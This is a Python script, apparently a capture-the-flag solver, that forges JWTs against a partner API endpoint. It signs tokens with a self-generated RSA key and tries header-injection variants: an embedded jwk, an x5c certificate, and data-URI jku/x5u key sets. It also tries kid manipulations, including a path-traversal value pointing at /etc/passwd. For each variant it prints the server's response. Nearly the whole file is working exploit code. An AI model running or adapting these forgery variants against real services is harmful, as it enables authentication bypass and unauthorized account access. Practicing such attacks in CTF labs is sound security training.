import json, urllib.request, urllib.error, time, base64, hashlib
from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives import hashes, serialization
BASE="https://55ff1f81eab49bd68d17.ctfbox.net"
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def ub64(s): return base64.urlsafe_b64decode(s+"="*(-len(s)%4))
# generate our own 2048 key
priv=rsa.generate_private_key(public_exponent=65537,key_size=2048)
pub=priv.public_key()
num=pub.public_numbers()
jwk={"kty":"RSA","n":b64u(num.n.to_bytes((num.n.bit_length()+7)//8,"big")),"e":b64u(num.e.to_bytes((num.e.bit_length()+7)//8,"big")),"use":"sig","kid":"fm-partner-f","alg":"RS256"}
der=pub.public_bytes(serialization.Encoding.DER,serialization.PublicFormat.SubjectPublicKeyInfo)
jwk_x5c=base64.b64encode(der).decode()
def sign(hdr,payload):
    si=(b64u(json.dumps(hdr,separators=(",",":")).encode())+"."+b64u(json.dumps(payload,separators=(",",":")).encode())).encode()
    sig=priv.sign(si,padding.PKCS1v15(),hashes.SHA256())
    return si.decode()+"."+b64u(sig)
pay={"exp":9999999999,"iat":1797875972,"scope":"partner","sub":"PA-3RYPFXUC"}
variants={
 "jwk_embedded": {"alg":"RS256","typ":"JWT","jwk":jwk},
 "jwk_no_kid": {"alg":"RS256","typ":"JWT","jwk":jwk},
 "jwk_plus_kid": {"alg":"RS256","kid":"fm-partner-f","typ":"JWT","jwk":jwk},
 "x5c": {"alg":"RS256","typ":"JWT","x5c":[jwk_x5c]},
 "x5u_data": {"alg":"RS256","kid":"fm-partner-f","typ":"JWT","x5u":"data:application/json;base64,"+base64.b64encode(json.dumps({"keys":[jwk]}).encode()).decode()},
 "jku_data": {"alg":"RS256","kid":"fm-partner-f","typ":"JWT","jku":"data:application/json;base64,"+base64.b64encode(json.dumps({"keys":[jwk]}).encode()).decode()},
 "kid_empty": {"alg":"RS256","kid":"","typ":"JWT"},
 "kid_missing": {"alg":"RS256","typ":"JWT"},
 "kid_null": {"alg":"RS256","kid":None,"typ":"JWT"},
 "kid_unknown": {"alg":"RS256","kid":"fm-partner-x","typ":"JWT"},
 "kid_traversal": {"alg":"RS256","kid":"../../../../etc/passwd","typ":"JWT"},
 "kid_self": {"alg":"RS256","kid":"./public.pem","typ":"JWT"},
}
def req(path,token):
    h={"Accept":"application/json","User-Agent":"argus/1.0","Authorization":"Bearer "+token}
    r=urllib.request.Request(BASE+path,headers=h,method="GET")
    try:
        with urllib.request.urlopen(r,timeout=30) as resp: return resp.status,resp.read().decode()
    except urllib.error.HTTPError as e: return e.code,e.read().decode()
    except Exception as e: return -1,str(e)
for name,hdr in variants.items():
    tok=sign(hdr,pay)
    st,b=req("/api/partner/v1/session",tok)
    print(f"{name:14s} -> {st} {b[:110]}")
    time.sleep(0.25)
